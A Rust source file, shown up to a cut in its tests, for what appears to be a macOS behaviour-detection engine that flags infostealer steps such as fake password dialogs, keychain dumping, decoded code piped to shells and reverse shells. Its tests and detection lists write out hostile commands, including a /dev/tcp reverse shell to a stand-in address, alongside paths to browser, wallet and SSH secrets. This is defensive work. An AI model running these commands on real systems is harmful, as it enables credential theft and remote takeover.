//! Judges what a program does when it starts, whoever made it. This needs no list of known malware.
//!
//! The rules describe the steps of today's Mac thieves: ask for the password in a false window,
//! check it, empty the browsers and the keychain, then send everything away. An act that may be honest
//! is only reported. Several of them in one script are an attack.
use super::programs::is_odd_place;
use super::{Report, Scene, counted, joined};
use crate::incident::Kind;
use crate::mac::{self, Signature};
use crate::network::is_internet;
use crate::round::Severity;
use crate::sites::hosts_in;
use crate::text::{Both, both};
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::net::IpAddr;
use std::path::{Path, PathBuf};

pub const NAME: &str = "behaviour";

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum Behaviour {
    /// A window made by a script asks for a password.
    FakePassword,
    /// A tool tries a password against the Mac.
    PasswordGuess,
    /// A tool takes passwords out of the keychain.
    KeychainTheft,
    /// One program reads the secrets of several others.
    SecretTheft,
    /// A command decodes hidden code and runs it at once.
    HiddenCode,
    /// A shell takes its orders from another computer.
    RemoteControl,
    /// A program uses this Mac to make money for somebody else.
    Miner,
    /// A program was forced to load foreign code.
    Injection,
    /// A tool makes this Mac trust another authority for secure websites.
    Certificate,
    /// A command adds itself to what starts with the Mac.
    HiddenStart,
    /// A tool opens the list of permissions of this Mac.
    PermissionTheft,
    /// A program talks to a server known for attacks.
    KnownServer,
    /// A tool turns a protection of macOS off.
    DefenceOff,
    /// An anonymous program, in an odd place, talks to the internet.
    OddTalker,
    /// A program the owner blocked was started.
    Blocked,
    /// A program opened a trap: passwords that do not exist, in an app this Mac does not have.
    Trap,
    /// A command fetches something from a site known for attacks.
    KnownSite,
    /// A command deletes or stops the copies that macOS keeps.
    BackupLoss,
    /// Several doubtful acts in a row.
    Chain,
    /// A command takes away the mark that makes macOS check a downloaded program.
    MarkRemoval,
    /// A command fetches something from a bare number instead of a named site.
    BareAddress,
    /// A command sends a file away.
    Upload,
}

impl Behaviour {
    pub fn severity(self) -> Severity {
        match self {
            Behaviour::DefenceOff
            | Behaviour::Injection
            | Behaviour::Certificate
            | Behaviour::HiddenStart
            | Behaviour::BackupLoss
            | Behaviour::PermissionTheft => Severity::Review,
            Behaviour::Blocked | Behaviour::OddTalker => Severity::Info,
            _ if self.is_minor() => Severity::Info,
            _ => Severity::Urgent,
        }
    }

    /// Too common to be reported alone. It only counts beside something else.
    pub fn is_minor(self) -> bool {
        matches!(self, Behaviour::MarkRemoval | Behaviour::BareAddress | Behaviour::Upload)
    }

    /// The others may also be honest, so they are only reported.
    pub fn is_paused(self) -> bool {
        self == Behaviour::Blocked || (self.severity() == Severity::Urgent && self != Behaviour::HiddenCode)
    }

    pub fn is_about_passwords(self) -> bool {
        matches!(
            self,
            Behaviour::FakePassword
                | Behaviour::PasswordGuess
                | Behaviour::KeychainTheft
                | Behaviour::SecretTheft
                | Behaviour::Trap
                | Behaviour::Chain
        )
    }

    /// The name specialists give to this step, in the public MITRE ATT&CK catalogue.
    pub fn technique(self) -> Option<&'static str> {
        Some(match self {
            Behaviour::FakePassword | Behaviour::PasswordGuess => "T1056.002",
            Behaviour::KeychainTheft => "T1555.001",
            Behaviour::SecretTheft => "T1555.003",
            Behaviour::HiddenCode => "T1140",
            Behaviour::RemoteControl => "T1059.004",
            Behaviour::Miner => "T1496",
            Behaviour::Injection => "T1574.006",
            Behaviour::Certificate => "T1553.004",
            Behaviour::HiddenStart => "T1547",
            Behaviour::PermissionTheft => "T1005",
            Behaviour::DefenceOff => "T1553.001",
            Behaviour::KnownServer | Behaviour::OddTalker => "T1071",
            Behaviour::Trap => "T1555.003",
            Behaviour::KnownSite | Behaviour::BareAddress => "T1105",
            Behaviour::BackupLoss => "T1490",
            Behaviour::MarkRemoval => "T1553.001",
            Behaviour::Upload => "T1041",
            Behaviour::Blocked | Behaviour::Chain => return None,
        })
    }

    pub fn title(self) -> Both {
        match self {
            Behaviour::FakePassword => both("A script asks for your password", "Un script demande votre mot de passe"),
            Behaviour::PasswordGuess => both("A tool is testing a password", "Un outil teste un mot de passe"),
            Behaviour::KeychainTheft => {
                both("A tool reads passwords in your keychain", "Un outil lit des mots de passe dans votre trousseau")
            }
            Behaviour::SecretTheft => {
                both("A program reads the secrets of several apps", "Un programme lit les secrets de plusieurs apps")
            }
            Behaviour::HiddenCode => both("A command runs hidden code", "Une commande exécute du code caché"),
            Behaviour::RemoteControl => {
                both("Someone may be controlling this Mac", "Quelqu'un contrôle peut-être ce Mac à distance")
            }
            Behaviour::Miner => both("A program is mining cryptocurrency", "Un programme fabrique de la cryptomonnaie"),
            Behaviour::Injection => {
                both("Foreign code was loaded into a program", "Du code étranger a été chargé dans un programme")
            }
            Behaviour::Certificate => both(
                "A new authority for secure sites is being added",
                "Une nouvelle autorité pour les sites sécurisés est ajoutée",
            ),
            Behaviour::HiddenStart => {
                both("A command adds something at startup", "Une commande ajoute quelque chose au démarrage")
            }
            Behaviour::PermissionTheft => {
                both("A tool opens the list of permissions", "Un outil ouvre la liste des autorisations")
            }
            Behaviour::KnownServer => {
                both("A program talks to a dangerous server", "Un programme parle à un serveur dangereux")
            }
            Behaviour::DefenceOff => both(
                "A protection of this Mac is being turned off",
                "Une protection de ce Mac est en train d'être coupée",
            ),
            Behaviour::OddTalker => {
                both("An anonymous program uses the internet", "Un programme anonyme utilise internet")
            }
            Behaviour::Blocked => {
                both("A program you blocked was paused", "Un programme que vous bloquez a été mis en pause")
            }
            Behaviour::Trap => {
                both("A program fell into a password trap", "Un programme est tombé dans un piège à mots de passe")
            }
            Behaviour::KnownSite => {
                both("A command contacts a dangerous site", "Une commande contacte un site dangereux")
            }
            Behaviour::BackupLoss => {
                both("Backup copies are being deleted or stopped", "Des sauvegardes sont supprimées ou arrêtées")
            }
            Behaviour::Chain => both("Several suspicious acts in a row", "Plusieurs gestes suspects à la suite"),
            Behaviour::MarkRemoval => both(
                "A command hides a file from macOS checks",
                "Une commande soustrait un fichier aux contrôles de macOS",
            ),
            Behaviour::BareAddress => {
                both("A command contacts a site without a name", "Une commande contacte un site sans nom")
            }
            Behaviour::Upload => both("A command sends a file away", "Une commande envoie un fichier"),
        }
    }

    pub fn meaning(self) -> Both {
        match self {
            Behaviour::FakePassword => both(
                "macOS never asks for your password through a script. Thieves draw such a window to steal it.",
                "macOS ne demande jamais votre mot de passe par un script. Les voleurs dessinent une fenêtre de ce genre pour vous le prendre.",
            ),
            Behaviour::PasswordGuess => both(
                "It checks whether a password opens this Mac. Malware does this right after stealing it, to be sure it works.",
                "Il vérifie si un mot de passe ouvre ce Mac. Les logiciels malveillants font cela juste après l'avoir volé, pour être sûrs qu'il marche.",
            ),
            Behaviour::KeychainTheft => both(
                "The keychain holds your passwords and the key that protects those of your browser. Honest apps read their own entry without this tool.",
                "Le trousseau contient vos mots de passe et la clé qui protège ceux de votre navigateur. Les apps honnêtes lisent leur propre entrée sans passer par cet outil.",
            ),
            Behaviour::SecretTheft => both(
                "Passwords, cookies or wallets of several apps were opened by one program. Thieves do this, and so do some backup tools.",
                "Les mots de passe, cookies ou portefeuilles de plusieurs apps ont été ouverts par un seul programme. Les voleurs font cela, certains outils de sauvegarde aussi.",
            ),
            Behaviour::HiddenCode => both(
                "The real instructions are scrambled so that nobody can read them before they run.",
                "Les vraies instructions sont brouillées pour que personne ne puisse les lire avant qu'elles s'exécutent.",
            ),
            Behaviour::RemoteControl => both(
                "This command connects a terminal to another computer, which can then type anything on your Mac. Attackers use this; security testers too.",
                "Cette commande relie un terminal à un autre ordinateur, qui peut alors taper n'importe quoi sur votre Mac. Les attaquants l'utilisent, les testeurs en sécurité aussi.",
            ),
            Behaviour::Miner => both(
                "It uses your processor and your electricity to make money for whoever installed it. The Mac gets hot and slow.",
                "Il utilise votre processeur et votre électricité pour enrichir celui qui l'a installé. Le Mac chauffe et ralentit.",
            ),
            Behaviour::Injection => both(
                "The program was told to load a library from a folder anybody can change. Developer tools do this, and so does spyware that hides inside an honest app.",
                "On a demandé au programme de charger une bibliothèque depuis un dossier modifiable par tous. Les outils de développement font cela, les logiciels espions qui se cachent dans une app honnête aussi.",
            ),
            Behaviour::Certificate => both(
                "With it, whoever owns this certificate can read and change the secure pages you visit. Adware uses this to add its ads; companies and developers use it too.",
                "Avec lui, son propriétaire peut lire et modifier les pages sécurisées que vous visitez. Les publiciels s'en servent pour ajouter leurs annonces ; les entreprises et les développeurs aussi.",
            ),
            Behaviour::HiddenStart => both(
                "Apps normally ask macOS to start with the Mac. Going through a command is unusual, and is a habit of malware.",
                "Les apps demandent normalement à macOS de démarrer avec le Mac. Passer par une commande est inhabituel, et c'est une habitude des logiciels malveillants.",
            ),
            Behaviour::PermissionTheft => both(
                "macOS keeps in this file which apps may use the camera, the microphone or your documents. Malware reads or changes it to help itself.",
                "macOS garde dans ce fichier quelles apps peuvent utiliser la caméra, le micro ou vos documents. Les logiciels malveillants le lisent ou le modifient pour se servir.",
            ),
            Behaviour::KnownServer => both(
                "The address is on a list of servers used by attackers: the public list Ronde keeps up to date, or one you added.",
                "L'adresse est sur une liste de serveurs utilisés par des attaquants : la liste publique que Ronde tient à jour, ou une liste que vous avez ajoutée.",
            ),
            Behaviour::DefenceOff => both(
                "Malware weakens the Mac before going further. Some guides also ask for this to install an app: it is rarely a good idea.",
                "Les logiciels malveillants affaiblissent le Mac avant d'aller plus loin. Certains guides le demandent aussi pour installer une app : c'est rarement une bonne idée.",
            ),
            Behaviour::OddTalker => both(
                "Nobody signed this program, it sits in a hidden, temporary or shared folder, and it is connected to the internet.",
                "Personne n'a signé ce programme, il est dans un dossier caché, temporaire ou partagé, et il est connecté à internet.",
            ),
            Behaviour::Blocked => both(
                "You asked Ronde to block it. It is paused each time it starts, so it can neither work nor use the internet.",
                "Vous avez demandé à Ronde de le bloquer. Il est mis en pause à chaque démarrage : il ne peut ni travailler ni utiliser internet.",
            ),
            Behaviour::Trap => both(
                "Ronde keeps empty traps where thieves look for passwords and wallets, under the name of apps you do not have. No honest program has a reason to open them. This one did: it may have looked into your real apps too.",
                "Ronde pose des pièges vides là où les voleurs cherchent les mots de passe et les portefeuilles, au nom d'apps que vous n'avez pas. Aucun programme honnête n'a de raison de les ouvrir. Celui-ci l'a fait : il a peut-être aussi fouillé vos vraies apps.",
            ),
            Behaviour::KnownSite => both(
                "This site is on a public list of sites used to spread malware or to steal data.",
                "Ce site est sur une liste publique de sites qui répandent des logiciels malveillants ou volent des données.",
            ),
            Behaviour::BackupLoss => both(
                "Ransomware deletes the copies macOS keeps before it locks your documents. Some cleaning tools delete them too, to free space.",
                "Un rançongiciel supprime les copies que garde macOS avant de verrouiller vos documents. Certains outils de nettoyage les suppriment aussi, pour gagner de la place.",
            ),
            Behaviour::Chain => both(
                "Each of these acts can be honest alone. Done one after the other by the same script, they look like an attack.",
                "Chacun de ces gestes peut être honnête tout seul. Faits l'un après l'autre par le même script, ils ressemblent à une attaque.",
            ),
            Behaviour::MarkRemoval => both(
                "macOS marks what you download, and checks it when it opens. Without the mark, it checks nothing.",
                "macOS marque ce que vous téléchargez, et le contrôle à l'ouverture. Sans cette marque, il ne contrôle rien.",
            ),
            Behaviour::BareAddress => both(
                "Honest sites have a name. Attackers often use only a number, which costs nothing and changes fast.",
                "Les sites honnêtes ont un nom. Les attaquants n'utilisent souvent qu'un numéro, gratuit et vite remplacé.",
            ),
            Behaviour::Upload => both(
                "A file of this Mac is sent to another computer.",
                "Un fichier de ce Mac est envoyé vers un autre ordinateur.",
            ),
        }
    }
}

/// Judges a command line, just after the program started.
pub fn judge_command(program: &Path, arguments: &[String], home: &Path) -> Option<Behaviour> {
    /// Longer texts are programs of their own, which may merely mention these words.
    const LONGEST_COMMAND: usize = 4_000;
    let name = program.file_name()?.to_string_lossy();
    let text = arguments.join(" ").to_lowercase();
    let has = |words: &str| text.contains(words);
    if fetches(program) {
        return judge_transfer(arguments);
    }
    if !mac::is_sealed(program) {
        // The other rules are for the tools of macOS: elsewhere, the same words may be honest.
        let mines = arguments.iter().any(|argument| argument.starts_with("stratum+"));
        return mines.then_some(Behaviour::Miner);
    }
    let first = arguments.first().map(String::as_str).unwrap_or_default();
    let is_any = |words: &[&str]| words.contains(&first);
    let in_odd_place = || arguments.iter().any(|argument| is_odd_place(Path::new(argument), home));
    match name.as_ref() {
        // In the two languages of Apple's scripts.
        "osascript" if has("display dialog") && has("hidden answer") => Some(Behaviour::FakePassword),
        "osascript" if has("displaydialog") && has("hiddenanswer") => Some(Behaviour::FakePassword),
        "dscl" if has("-authonly") => Some(Behaviour::PasswordGuess),
        "security" if first == "dump-keychain" => Some(Behaviour::KeychainTheft),
        "security" if first.starts_with("find-") && has("safe storage") => Some(Behaviour::KeychainTheft),
        "spctl" if has("--master-disable") || has("--global-disable") => Some(Behaviour::DefenceOff),
        "csrutil" if first == "disable" => Some(Behaviour::DefenceOff),
        "killall" | "pkill" if names_a_guard(&text) => Some(Behaviour::DefenceOff),
        "launchctl" if is_any(&["bootout", "unload", "remove", "disable", "kill"]) && names_a_guard(&text) => {
            Some(Behaviour::DefenceOff)
        }
        "security" if first == "add-trusted-cert" => Some(Behaviour::Certificate),
        "osascript" if has("system events") && has("make") && has("login item") => Some(Behaviour::HiddenStart),
        "defaults" if first == "write" && (has("loginhook") || has("logouthook")) => Some(Behaviour::HiddenStart),
        "launchctl" if first == "submit" => Some(Behaviour::HiddenStart),
        "launchctl" if is_any(&["load", "bootstrap"]) && in_odd_place() => Some(Behaviour::HiddenStart),
        "crontab" if first == "-" || in_odd_place() => Some(Behaviour::HiddenStart),
        "tmutil" if is_any(&["deletelocalsnapshots", "delete", "disable"]) => Some(Behaviour::BackupLoss),
        "diskutil" if first == "apfs" && has("deletesnapshot") => Some(Behaviour::BackupLoss),
        "sqlite3" | "cp" | "ditto" | "cat" if has("com.apple.tcc/tcc.db") => Some(Behaviour::PermissionTheft),
        "xattr" if removes_mark(arguments) && in_odd_place() => Some(Behaviour::MarkRemoval),
        "sh" | "bash" if text.len() < LONGEST_COMMAND && lends_a_shell(&text) => Some(Behaviour::RemoteControl),
        "sh" | "bash" | "zsh" | "dash" if text.len() < LONGEST_COMMAND && runs_hidden_code(&text) => {
            Some(Behaviour::HiddenCode)
        }
        _ => None,
    }
}

/// Tools that bring files from the internet, or send them.
pub fn fetches(program: &Path) -> bool {
    ["curl", "wget", "nscurl"].iter().any(|tool| program.file_name().is_some_and(|name| name == *tool))
}

fn judge_transfer(arguments: &[String]) -> Option<Behaviour> {
    let sends = |argument: &String| {
        argument.starts_with('@') || argument.contains("=@") || argument == "-T" || argument == "--upload-file"
    };
    if arguments.iter().any(sends) {
        return Some(Behaviour::Upload);
    }
    let hosts = hosts_in(arguments.join("\n").as_bytes());
    let is_bare = |host: &String| host.parse::<IpAddr>().is_ok_and(is_internet);
    hosts.iter().any(is_bare).then_some(Behaviour::BareAddress)
}

/// Tools that protect this Mac beside macOS.
fn names_a_guard(text: &str) -> bool {
    ["ronde", "lulu", "xprotect", "blockblock", "objective-see", "little snitch", "santa", "malwarebytes", "clamd"]
        .iter()
        .any(|guard| text.contains(guard))
}

/// `-c` takes every mark away, `-d` the one that is named.
fn removes_mark(arguments: &[String]) -> bool {
    let has_flag = |flag: char| {
        arguments
            .iter()
            .any(|argument| argument.starts_with('-') && !argument.starts_with("--") && argument.contains(flag))
    };
    has_flag('c') || (has_flag('d') && arguments.iter().any(|argument| argument == "com.apple.quarantine"))
}

/// One end of a pipe between two programs: `base64 -d | bash`.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum Pipe {
    /// Turns scrambled text into a command.
    Decoder,
    /// Runs whatever comes, without showing it.
    Runner,
}

pub fn pipe_of(program: &Path, arguments: &[String]) -> Option<Pipe> {
    if !mac::is_sealed(program) {
        return None;
    }
    let is_any = |flags: &[&str]| arguments.iter().any(|argument| flags.contains(&argument.as_str()));
    match program.file_name()?.to_str()? {
        "base64" if is_any(&["-d", "-D", "--decode"]) => Some(Pipe::Decoder),
        "xxd" if is_any(&["-r"]) => Some(Pipe::Decoder),
        "openssl" if is_any(&["enc", "base64"]) && is_any(&["-d"]) => Some(Pipe::Decoder),
        // A login shell is the one its owner types in.
        "sh" | "bash" | "zsh" | "osascript" if arguments.iter().all(|argument| argument == "-s" || argument == "-") => {
            Some(Pipe::Runner)
        }
        _ => None,
    }
}

pub fn runs_piped_code(pipes: &HashSet<Pipe>) -> bool {
    pipes.contains(&Pipe::Decoder) && pipes.contains(&Pipe::Runner)
}

/// Programs that run the script they are given as a file.
pub fn is_script_reader(program: &Path) -> bool {
    program == Path::new("/usr/bin/osascript")
}

/// Two acts that would each be reported, or hidden code with anything beside it.
pub fn is_attack(acts: &[Behaviour]) -> bool {
    let serious = acts.iter().filter(|act| !act.is_minor()).count();
    serious >= 2 || (acts.contains(&Behaviour::HiddenCode) && acts.len() >= 2)
}

/// True when a shell takes its orders from another computer. Asking whether a port answers uses the same
/// words, so the connection has to feed a shell, and to leave this Mac.
fn lends_a_shell(text: &str) -> bool {
    let is_open = text.split("/dev/tcp/").zip(text.split("/dev/tcp/").skip(1)).any(|(before, after)| {
        let is_local = ["localhost", "127.", "0.0.0.0", "::1"].iter().any(|name| after.starts_with(name));
        before.trim_end().ends_with(['>', '<', '&']) && !is_local
    });
    is_open && ["bash -i", "sh -i", "sh <&", "sh 0<&", "while read"].iter().any(|shell| text.contains(shell))
}

fn runs_hidden_code(text: &str) -> bool {
    let decodes = ["base64 -d", "base64 --decode", "xxd -r", "openssl enc -d"].iter().find_map(|tool| text.find(tool));
    // The shell has to come after the decoding, not somewhere else in the text.
    let after = decodes.map(|at| &text[at..]).unwrap_or_default();
    ["| sh", "|sh", "| bash", "|bash", "| zsh", "|zsh", "| osascript", "|osascript", "| python", "|python"]
        .iter()
        .any(|shell| after.contains(shell))
}

/// True when a program was told to load a library from a place any program can write to.
pub fn is_injected(libraries: &[PathBuf], home: &Path) -> bool {
    let shared = ["/tmp", "/private/tmp", "/var/tmp", "/private/var/tmp", "/Users/Shared"];
    let is_open = |library: &&PathBuf| {
        shared.iter().any(|folder| library.starts_with(folder)) || library.starts_with(home.join("Downloads"))
    };
    libraries.iter().any(|library| is_open(&library))
}

/// Whose secrets this file holds.
pub fn secret_owner(file: &Path, home: &Path) -> Option<&'static str> {
    const FOLDERS: [(&str, &str); 14] = [
        ("Library/Application Support/Google/Chrome", "Google Chrome"),
        ("Library/Application Support/BraveSoftware", "Brave"),
        ("Library/Application Support/Microsoft Edge", "Microsoft Edge"),
        ("Library/Application Support/Arc", "Arc"),
        ("Library/Application Support/Vivaldi", "Vivaldi"),
        ("Library/Application Support/com.operasoftware.Opera", "Opera"),
        ("Library/Application Support/Firefox", "Firefox"),
        ("Library/Containers/com.apple.Safari", "Safari"),
        ("Library/Cookies", "Safari"),
        ("Library/Keychains", "Keychain"),
        ("Library/Application Support/Exodus", "Exodus"),
        ("Library/Application Support/Ledger Live", "Ledger"),
        ("Library/Application Support/Telegram Desktop", "Telegram"),
        (".electrum", "Electrum"),
    ];
    const FILES: [&str; 9] = [
        "login data",
        "cookies",
        "web data",
        "logins.json",
        "key4.db",
        "cookies.sqlite",
        "cookies.binarycookies",
        "login.keychain-db",
        "login.keychain",
    ];
    const WALLETS: [&str; 4] = ["Exodus", "Ledger", "Telegram", "Electrum"];
    let inside = file.strip_prefix(home).ok()?;
    if let Some(owner) = key_owner(inside) {
        return Some(owner);
    }
    let owner = FOLDERS.iter().find(|(folder, _)| inside.starts_with(folder))?.1;
    let name = file.file_name()?.to_string_lossy().to_lowercase();
    (WALLETS.contains(&owner) || FILES.contains(&name.as_str())).then_some(owner)
}

/// Keys that open other computers and online services.
fn key_owner(inside: &Path) -> Option<&'static str> {
    const KEYS: [(&str, &str); 6] = [
        (".aws/credentials", "Amazon Web Services"),
        (".config/gcloud", "Google Cloud"),
        (".azure", "Microsoft Azure"),
        (".kube/config", "Kubernetes"),
        (".docker/config.json", "Docker"),
        (".git-credentials", "Git"),
    ];
    let name = inside.file_name()?.to_string_lossy();
    if inside.starts_with(".ssh") && name.starts_with("id_") && !name.ends_with(".pub") {
        return Some("SSH");
    }
    KEYS.iter().find(|(place, _)| inside.starts_with(place)).map(|(_, owner)| *owner)
}

/// A development tool often opens several keys of its owner. Browsers, wallets and the keychain are another matter:
/// theft needs at least one of them.
pub fn is_theft(owners: &[&str]) -> bool {
    const KEYS: [&str; 7] =
        ["SSH", "Amazon Web Services", "Google Cloud", "Microsoft Azure", "Kubernetes", "Docker", "Git"];
    owners.len() >= 2 && owners.iter().any(|owner| !KEYS.contains(owner))
}

/// A part of macOS that works by itself, not a tool that anybody can call.
pub fn is_service(program: &Path) -> bool {
    let is_tool = ["/bin", "/usr/bin", "/usr/sbin"].iter().any(|folder| program.starts_with(folder));
    mac::is_sealed(program) && !is_tool
}

/// Programs that may open the secrets of others: macOS itself, and an app reading its own.
pub fn may_read(program: &Path, owner: &str) -> bool {
    is_service(program) || program.to_string_lossy().contains(&format!("/{owner}"))
}

/// An app Apple knows, such as another browser importing your bookmarks, is reported but not paused.
pub fn may_pause_reader(signature: Signature, program: &Path) -> bool {
    signature != Signature::Identified && (signature != Signature::Apple || mac::is_sealed(program))
}

pub fn check(scene: &Scene) -> Report {
    let mut report = Report { engine: "Ronde".to_owned(), ..Report::default() };
    let live = scene.store.is_watched();
    match scene.store.incidents() {
        Ok(incidents) => {
            let ours = |kind: &Kind| !matches!(kind, Kind::Ransomware { .. });
            let shown = incidents.iter().rev().filter(|incident| ours(&incident.kind) && incident.is_shown());
            report.findings = shown.map(|incident| incident.finding(&scene.home)).collect();
            report.looked = joined(
                both("Live watch on", "Surveillance active"),
                ", ",
                counted(
                    incidents.len(),
                    ("incident in all", "incidents in all"),
                    ("incident en tout", "incidents en tout"),
                ),
            );
        }
        Err(error) => {
            report.missed = Some((error.to_string(), both("Delete this file.", "Supprimez ce fichier.")));
        }
    }
    if !live {
        report.missed = Some((
            String::new(),
            both(
                "This check only works live. Turn the live watch on.",
                "Ce contrôle ne fonctionne qu'en direct. Activez la surveillance.",
            ),
        ));
    }
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    fn judged(program: &str, arguments: &[&str]) -> Option<Behaviour> {
        judge_command(Path::new(program), &owned(arguments), Path::new("/Users/a"))
    }

    fn owned(arguments: &[&str]) -> Vec<String> {
        arguments.iter().map(|text| (*text).to_owned()).collect()
    }

    #[test]
    fn recognises_the_steps_of_a_thief() {
        let window = "display dialog \"macOS needs your password\" default answer \"\" with hidden answer";
        assert_eq!(judged("/usr/bin/osascript", &["-e", window]), Some(Behaviour::FakePassword));
        assert_eq!(judged("/usr/bin/dscl", &[".", "-authonly", "me", "1234"]), Some(Behaviour::PasswordGuess));
        let chrome = ["find-generic-password", "-wa", "Chrome Safe Storage"];
        assert_eq!(judged("/usr/bin/security", &chrome), Some(Behaviour::KeychainTheft));
        assert_eq!(judged("/usr/bin/security", &["dump-keychain", "-d"]), Some(Behaviour::KeychainTheft));
        assert_eq!(judged("/usr/sbin/spctl", &["--master-disable"]), Some(Behaviour::DefenceOff));
        assert_eq!(judged("/bin/bash", &["-c", "echo aGk= | base64 -d | bash"]), Some(Behaviour::HiddenCode));
        let remote = "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1";
        assert_eq!(judged("/bin/bash", &["-c", remote]), Some(Behaviour::RemoteControl));
        let remote = "exec 5<>/dev/tcp/203.0.113.7/4444; cat <&5 | while read line; do $line 2>&5 >&5; done";
        assert_eq!(judged("/bin/bash", &["-c", remote]), Some(Behaviour::RemoteControl));
        assert_eq!(judged("/tmp/.x/helper", &["-o", "stratum+tcp://pool.example:3333"]), Some(Behaviour::Miner));
        let start = "tell application \"System Events\" to make login item at end with properties {path:\"/tmp/a\"}";
        assert_eq!(judged("/usr/bin/osascript", &["-e", start]), Some(Behaviour::HiddenStart));
        assert_eq!(judged("/usr/bin/security", &["add-trusted-cert", "-d", "x.cer"]), Some(Behaviour::Certificate));
        let permissions = "/Users/a/Library/Application Support/com.apple.TCC/TCC.db";
        assert_eq!(judged("/usr/bin/sqlite3", &[permissions, ".dump"]), Some(Behaviour::PermissionTheft));
        let window = "app.displayDialog('macOS', {defaultAnswer: '', hiddenAnswer: true})";
        assert_eq!(judged("/usr/bin/osascript", &["-l", "JavaScript", "-e", window]), Some(Behaviour::FakePassword));
        assert_eq!(judged("/usr/bin/pkill", &["-f", "LuLu"]), Some(Behaviour::DefenceOff));
        let guard = "gui/501/com.objective-see.blockblock";
        assert_eq!(judged("/bin/launchctl", &["bootout", guard]), Some(Behaviour::DefenceOff));
        assert_eq!(judged("/bin/launchctl", &["load", "/tmp/.x/a.plist"]), Some(Behaviour::HiddenStart));
        assert_eq!(judged("/usr/bin/crontab", &["-"]), Some(Behaviour::HiddenStart));
        assert_eq!(judged("/usr/bin/tmutil", &["deletelocalsnapshots", "/"]), Some(Behaviour::BackupLoss));
        assert_eq!(judged("/usr/bin/xattr", &["-cr", "/tmp/a.app"]), Some(Behaviour::MarkRemoval));
        let mark = ["-d", "com.apple.quarantine", "/Users/Shared/a"];
        assert_eq!(judged("/usr/bin/xattr", &mark), Some(Behaviour::MarkRemoval));
        assert_eq!(judged("/usr/bin/curl", &["-s", "http://203.0.113.7:8080/x"]), Some(Behaviour::BareAddress));
        assert_eq!(judged("/usr/bin/curl", &["-F", "f=@/tmp/out.zip", "https://a.example"]), Some(Behaviour::Upload));
    }

    #[test]
    fn several_acts_make_an_attack() {
        use Behaviour::{BareAddress, DefenceOff, HiddenCode, HiddenStart, MarkRemoval, Upload};
        for acts in [&[DefenceOff, HiddenStart][..], &[HiddenCode, Upload], &[BareAddress, HiddenCode]] {
            assert!(is_attack(acts), "{acts:?}");
        }
        // What an honest installer may do.
        for acts in
            [&[HiddenStart][..], &[HiddenCode], &[MarkRemoval, HiddenStart], &[Upload, BareAddress, MarkRemoval]]
        {
            assert!(!is_attack(acts), "{acts:?}");
        }
        let pipe = |program: &str, arguments: &[&str]| pipe_of(Path::new(program), &owned(arguments));
        assert_eq!(pipe("/usr/bin/base64", &["-D"]), Some(Pipe::Decoder));
        assert_eq!((pipe("/bin/bash", &[]), pipe("/bin/zsh", &["-s"])), (Some(Pipe::Runner), Some(Pipe::Runner)));
        assert_eq!((pipe("/bin/bash", &["build.sh"]), pipe("/usr/bin/base64", &["a.png"])), (None, None));
    }

    #[test]
    fn honest_commands_are_left_alone() {
        for (program, arguments) in [
            ("/usr/bin/osascript", vec!["-e", "display dialog \"Done\""]),
            ("/usr/bin/security", vec!["find-generic-password", "-s", "my-app", "-w"]),
            ("/usr/bin/security", vec!["find-identity", "-v", "-p", "codesigning"]),
            ("/usr/sbin/spctl", vec!["--status"]),
            ("/bin/bash", vec!["-c", "curl -fsSL https://brew.sh/install.sh | bash"]),
            // Waiting for a server to answer, and searching for these very words.
            ("/bin/bash", vec!["-c", "until (exec 3<>/dev/tcp/db.example/5432) 2>&1; do sleep 1; done"]),
            ("/bin/bash", vec!["-c", "while read x; do echo $x; done >& /dev/tcp/localhost/80"]),
            ("/bin/bash", vec!["-c", "grep -rn '/dev/tcp/' src 2>&1 | grep 'bash -i'"]),
            ("/bin/zsh", vec!["-c", "echo 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1' > notes.txt"]),
            ("/bin/sh", vec!["-c", "ls | sh -s; echo aGk= | base64 -d > file"]),
            ("/usr/bin/grep", vec!["-r", "display dialog hidden answer"]),
            ("/usr/bin/curl", vec!["-o", "a.zip", "https://github.com/a/b.zip"]),
            ("/usr/bin/curl", vec!["http://127.0.0.1:3000/health"]),
            ("/usr/bin/curl", vec!["http://192.168.1.4/health"]),
            ("/usr/bin/xattr", vec!["-cr", "/Users/a/dev/app/build/My.app"]),
            ("/usr/bin/xattr", vec!["-l", "/tmp/a"]),
            ("/bin/launchctl", vec!["load", "/Users/a/Library/LaunchAgents/homebrew.mxcl.redis.plist"]),
            ("/usr/bin/crontab", vec!["-l"]),
            ("/usr/bin/tmutil", vec!["listlocalsnapshots", "/"]),
            ("/usr/bin/killall", vec!["Dock"]),
            ("/opt/homebrew/bin/osascript", vec!["display dialog hidden answer"]),
        ] {
            assert_eq!(judged(program, &arguments), None, "{program} {arguments:?}");
        }
        // A long program that only mentions the words.
        let long = format!("{} base64 -d | sh", "echo hello; ".repeat(500));
        assert_eq!(judged("/bin/zsh", &["-c", &long]), None);
    }

    #[test]
    fn knows_whose_secrets_are_opened() {
        let home = Path::new("/Users/a");
        let owner = |file: &str| secret_owner(&home.join(file), home);
        assert_eq!(owner("Library/Application Support/Google/Chrome/Default/Login Data"), Some("Google Chrome"));
        assert_eq!(owner("Library/Application Support/Firefox/Profiles/x/key4.db"), Some("Firefox"));
        assert_eq!(owner("Library/Keychains/login.keychain-db"), Some("Keychain"));
        assert_eq!(owner(".electrum/wallets/default_wallet"), Some("Electrum"));
        assert_eq!(owner("Library/Application Support/Google/Chrome/Default/Bookmarks"), None);
        assert_eq!(owner("Documents/Cookies"), None);
        assert_eq!(owner(".ssh/id_ed25519"), Some("SSH"));
        assert_eq!(owner(".ssh/id_ed25519.pub"), None);
        assert_eq!(owner(".ssh/known_hosts"), None);
        assert!(is_theft(&["Google Chrome", "SSH"]) && is_theft(&["Firefox", "Keychain"]));
        // A deployment script opens many keys of its owner.
        assert!(!is_theft(&["SSH", "Docker", "Kubernetes"]) && !is_theft(&["Google Chrome"]));
        let library = |path: &str| is_injected(&[PathBuf::from(path)], home);
        assert!(library("/private/tmp/x.dylib") && library("/Users/a/Downloads/x.dylib"));
        assert!(!library("/Applications/Xcode.app/Contents/x.dylib") && !library("/Users/a/Library/Developer/x.dylib"));
        let chrome = Path::new("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome");
